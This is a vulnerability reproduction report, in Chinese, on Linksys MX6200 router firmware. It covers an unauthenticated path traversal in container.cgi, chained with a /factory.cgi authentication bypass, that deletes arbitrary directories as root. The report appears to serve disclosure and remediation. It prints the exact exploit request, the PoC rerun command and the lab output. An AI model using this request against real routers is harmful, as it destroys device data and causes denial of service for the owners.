# container.cgi c_name 路径穿越：无认证（经 /factory.cgi 绕过）以 root 执行 rm -rf 删除任意目录

**复现结果：PASS**

| 项目 | 值 |
|---|---|
| 漏洞编号 | VULN-container-cgi-traversal |
| 目标软件 | Linksys MX6200 (Velop Pro 6E) 固件 1.0.14.216738 |
| 实验镜像 | mx6200:1.0.14.216738（sha256:30a8cc61a9ef8c879fb8c485297d091eb89bcb96972168651a8f730b4c173f86） |
| 严重性（CVSS 3.1） | 9.1（`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H`，作为绕过链组合评分）；若仅按该脚本自身的 Basic 认证前置（PR:H）则为 6.5（`AV:N/AC:L/PR:H/UI:N/S:U/C:N/I:H/A:H`） |
| PoC | poc/VULN-container-cgi-traversal.py |
| 证据 | evidence/VULN-container-cgi-traversal.pcap（204 帧，sha256 3f065df8fd5b75b9fa2cdc0e5a37a96dc8613cedf229bf67a7db00032bc3a328） |
| 本次 nonce | RV-2f03394b4af23e67 |
| 复现日期 | 2026-12-19（UTC） |
| 验证方式 | repro-verify.sh 重跑 PoC 并校验 PCAP 含本次 nonce |

## 结论

`/www/cgi-bin/container.cgi` 从 QUERY_STRING 取 `c_name`，只做 `%2F`→`/` 解码与空格/加号替换，没有任何 `..` 过滤；当 `[ -d "${CONTAINER_DIR}/${NAME}" ]` 成立时执行 `rm -rf ${CONTAINER_DIR}/${NAME}`。配合 lighttpd 认证绕过（追加 `/factory.cgi`），未授权请求 `/cgi-bin/container.cgi/factory.cgi?CMD=remove&c_name=../../../../www/ui/local/dynamic` 返回 200 并输出 `removing container ...`，随后 `/ui/local/dynamic/index.html` 从 200 变为 404；同容器另一静态文件仍 200（服务存活）。

## 根因

`container.cgi:11-21` 的 `get_cgi_val()` 用 sed 从 `$QUERY_STRING` 取值，只做 `%20`→空格、`+`→空格、`%2F`→`/` 替换；`container.cgi:42-43` `CMD=$(get_cgi_val "CMD")`、`NAME=$(get_cgi_val "c_name")`。remove 分支（`container.cgi:63-77`）：

```sh
if [ "$CMD" == "remove" ] ; then
    if [ "$NAME" ] ; then
        if [ ! -d "${CONTAINER_DIR}/${NAME}" ] ; then
            echo "Continer ${NAME} is not installed<br>"
        else
            echo "removing container $NAME<br>"
            sleep 1
            sysevent set container::remove $NAME
            sleep 5
            /bin/lxc-stop -n $NAME --lxcpath=${CONTAINER_DIR}
            rm -rf ${CONTAINER_DIR}/${NAME}
        fi
    fi
fi
```

`CONTAINER_DIR=/var/config/container1`。本固件 rootfs 中 `/var -> /tmp/var`（符号链接），内核路径解析先展开软链：`/var/config/container1/../../..` → `/tmp`，因此要向上 4 层才到 `/`：`c_name=../../../../www/ui/local/dynamic` 使 `-d` 判定成立，`rm -rf` 实际删除 `/www/ui/local/dynamic`。该脚本自身不做任何认证，只依赖 lighttpd Basic 认证（由 `VULN-lt-auth-bypass` 绕过）。

## 前置条件

无需凭据（依赖 `VULN-lt-auth-bypass`）；或具备管理员 Basic 凭据直接调用。删除目标必须是存在的目录；`/var` 为指向 `/tmp/var` 的软链，路径需按软链展开层数计算。

## 对照与触发

- 载体：明文 HTTP 端口 `core/GetDeviceInfo`（携带 nonce），200 OK。
- 删除前：`GET /ui/local/dynamic/index.html` → **200**。
- 对照：无凭据直接 `GET /cgi-bin/container.cgi?CMD=remove&c_name=../../../www/ui/local/dynamic` → **401**（lighttpd Basic 认证拦截）。
- 触发：无凭据 `GET /cgi-bin/container.cgi/factory.cgi?CMD=remove&c_name=../../../../www/ui/local/dynamic` → **200**，响应体含 `removing container ../../../../www/ui/local/dynamic<br>`。
- 删除后：`GET /ui/local/dynamic/index.html` → **404**；`GET /ui/local/static/favicon.ico` → **200**（lighttpd 仍存活）。
- 说明：3 层 `../../../` 时脚本返回 `Continer ... is not installed`（`-d` 解析到 `/tmp/www` 不存在），4 层才命中；这也是为什么该路径在真机（同样 `/var -> /tmp/var`）上成立。

## 影响

以 root 任意删除存在的目录（overlay 可写层）：可删除 `/www/ui/local`、`/etc`、`/tmp` 等目录造成拒绝服务、清除认证或配置数据、迫使设备重置。`CMD=install` 分支另有写 `${CONTAINER_DIR}/$NAME/rootfs/etc/host_*` 的路径穿越写文件能力（本次未动态验证）。

## 证据与绑定

- PCAP：`evidence/VULN-container-cgi-traversal.pcap`，sha256 `3f065df8fd5b75b9fa2cdc0e5a37a96dc8613cedf229bf67a7db00032bc3a328`，204 帧，抓包接口 `lo0`，BPF 过滤 `tcp port 56940 or tcp port 56941`。
- 抓包窗口（UTC）：2026-12-19T04:40:22Z → 2026-12-19T04:40:29Z。
- 本次 nonce：`RV-2f03394b4af23e67`。PoC 把 `REPRO_NONCE` 以 `X-Repro-Nonce` 请求头带进明文 HTTP 请求（HTTPS 端口上的请求被 TLS 加密，故 HTTPS PoC 另向明文 HTTP 端口发一次带 nonce 的 JNAP 请求作为绑定载体）；PCAP 原始字节中可检出该 nonce。
- 复跑命令（在同一实验网关上）：

```bash
REPRO_NONCE=RV-2f03394b4af23e67 python3 poc/VULN-container-cgi-traversal.py --target https://127.0.0.1:56941
```
- 校验命令：`repro-verify.sh poc/VULN-container-cgi-traversal.py --target https://127.0.0.1:56941 --cve VULN-container-cgi-traversal --pcap evidence/VULN-container-cgi-traversal.pcap --nonce RV-2f03394b4af23e67 --report REPORT-VULN-container-cgi-traversal.md --update-manifest`（本报告撰写时已执行）。

## PoC 实测输出

```text
target=https://127.0.0.1:56941 host=127.0.0.1 https=56941 http=56940 nonce=RV-2f03394b4af23e67
[PASS] HTTP nonce carrier: unauth core/GetDeviceInfo over plain HTTP: HTTP 200 result=OK
[PASS] before: /ui/local/dynamic/index.html -> 200: HTTP 200
[PASS] control: direct /cgi-bin/container.cgi without credentials -> 401: HTTP 401
[PASS] trigger: unauth container.cgi/factory.cgi CMD=remove removes /www/ui/local/dynamic: HTTP 200 body[:140]='<HTML><HEAD>\n<script type=\'text/javascript\'>\nfunction Install(){\ncmd = document.getElementById("CMD");\ncmd.value = "install";\ndocument.getEl'
[PASS] after: /ui/local/dynamic/index.html -> 404 (directory deleted): HTTP 404
[PASS] server alive: /ui/local/static/favicon.ico -> 200: HTTP 200
REPRO_VERDICT: PASS unauthenticated GET /cgi-bin/container.cgi/factory.cgi?CMD=remove&c_name=../../../../www/ui/local/dynamic returned 'removing container' and /www/ui/local/dynamic disappeared (index.html 200 -> 404) as root
```

## 边界与未验证部分

- 只动态验证了 `CMD=remove` 对 `/www/ui/local/dynamic` 的删除；其他目标（如 `/www`、`/etc`）未逐一实测。
- `CMD=install`（写 `host_lan_ip/host_wan_ip/host_uuid` 并 `sysevent set container::get`）、`START`/`STOP` 分支未验证（容器运行时无对应 sysevent listener）。
- 该 PoC 会破坏 `/www/ui/local/dynamic`（UI 静态资源目录），复跑前需要新容器。
- qemu-user 下进程以 root 运行，与固件 root 语义一致；未在真实硬件上验证。

## 修复建议

- 对 `c_name` 做白名单校验（如 `^[A-Za-z0-9_-]+$`），并在拼接后用 `realpath` 检查必须位于 `CONTAINER_DIR` 之下再操作。
- 不要依赖 lighttpd Basic 认证：同时修复 `VULN-lt-auth-bypass`，并在脚本内做最小权限校验。
- 删除前不要 `rm -rf` 拼接未校验字符串；使用 `lxc-destroy` 等受控接口。
